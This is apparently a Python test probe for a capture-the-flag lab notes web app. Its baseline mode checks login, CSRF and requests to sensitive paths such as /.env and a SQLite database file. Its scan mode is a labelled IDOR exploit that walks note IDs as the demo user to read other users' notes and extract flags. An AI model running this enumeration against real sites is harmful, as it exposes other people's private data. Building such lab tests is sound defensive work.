"""Runs inside a helper container on the team network. Standard library only.

    python probe.py BASE_URL baseline   # normal use as the demo user, own notes only
    python probe.py BASE_URL scan       # open /notes/1..12/ as the demo user (the exploit)

Prints one JSON object with what it saw; the host-side test asserts on it.
"""
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"FLAG\{")
DEMO = {"username": "demo", "password": "demo-notes-2026"}


def client():
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar)), jar


def fetch(opener, url, data=None):
    try:
        r = opener.open(url, data=urllib.parse.urlencode(data).encode() if data else None,
                        timeout=10)
        return r.status, r.read().decode(), r.geturl()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace"), url


def path(url):
    return urllib.parse.urlsplit(url).path


def csrf(page):
    return re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)


def login(opener, base, creds):
    page = fetch(opener, f"{base}/login/")[1]
    return fetch(opener, f"{base}/login/", {"csrfmiddlewaretoken": csrf(page), **creds})


def baseline(base):
    out = {}
    pages = {}
    opener, jar = client()

    status, body, _ = fetch(opener, f"{base}/healthz")
    out["healthz"] = [status, body]

    # Anonymous visitors are sent to the login page.
    out["anonymous"] = {}
    for p in ["/", "/notes/1/", "/notes/5/", "/notes/new/"]:
        status, body, final = fetch(opener, f"{base}{p}")
        out["anonymous"][p] = path(final)
        pages[f"anonymous {p}"] = body
    pages["/login/"] = fetch(opener, f"{base}/login/")[1]
    out["demo_hint_on_login"] = "demo-notes-2026" in pages["/login/"]

    status, body, final = login(opener, base, {"username": "demo", "password": "nope"})
    out["wrong_password_refused"] = "Wrong username or password" in body
    status, body, final = login(opener, base, {"username": "admin", "password": "admin"})
    out["admin_guess_refused"] = "Wrong username or password" in body

    status, body, final = login(opener, base, DEMO)
    pages["list"] = body
    out["demo_login"] = path(final)
    out["list_titles"] = re.findall(r'<a href="/notes/\d+/">([^<]+)</a>', body)
    out["list_ids"] = [int(i) for i in re.findall(r'<a href="/notes/(\d+)/">', body)]

    out["own_notes"] = {}
    for pk in out["list_ids"]:
        status, body, _ = fetch(opener, f"{base}/notes/{pk}/")
        pages[f"/notes/{pk}/"] = body
        by = re.search(r"by ([a-z]+)", body)
        out["own_notes"][pk] = [status, by.group(1) if by else None]

    # Creating a note works and lands on its page.
    form = fetch(opener, f"{base}/notes/new/")[1]
    status, body, final = fetch(opener, f"{base}/notes/new/", {
        "csrfmiddlewaretoken": csrf(form), "title": "Probe note", "body": "Created by the probe."})
    pages["created"] = body
    out["create"] = {"final_path": path(final), "shown": "Created by the probe." in body}
    out["cookies"] = sorted(c.name for c in jar)

    status, _, _ = fetch(client()[0], f"{base}/login/", DEMO)
    out["post_without_csrf"] = status

    out["other_paths"] = {}
    for p in ["/admin/", "/static/", "/media/", "/debug/", "/does-not-exist", "/.env",
              "/notes.sqlite3", "/tmp/notes.sqlite3", "/lab.toml", "/notes/abc/",
              "/notes/999/", "/notes/0/"]:
        status, body, _ = fetch(opener, f"{base}{p}")
        out["other_paths"][p] = status
        pages[p] = body
    out["debug_markers"] = [p for p, b in pages.items()
                            if "Traceback" in b or "DEBUG = True" in b or "settings.py" in b]
    out["flag_seen_on"] = [p for p, b in pages.items() if FLAG_RE.search(b)]
    return out


def scan(base):
    opener, _ = client()
    login(opener, base, DEMO)
    out = {}
    for pk in range(1, 13):
        status, body, _ = fetch(opener, f"{base}/notes/{pk}/")
        if status != 200:
            continue
        by = re.search(r"by ([a-z]+)", body)
        flag = re.search(r"FLAG\{[0-9a-f]+\}", body)
        out[pk] = {"owner": by.group(1) if by else None, "flag": flag.group(0) if flag else None}
    return out


if __name__ == "__main__":
    base, mode = sys.argv[1].rstrip("/"), sys.argv[2]
    print(json.dumps({"baseline": baseline, "scan": scan}[mode](base)))
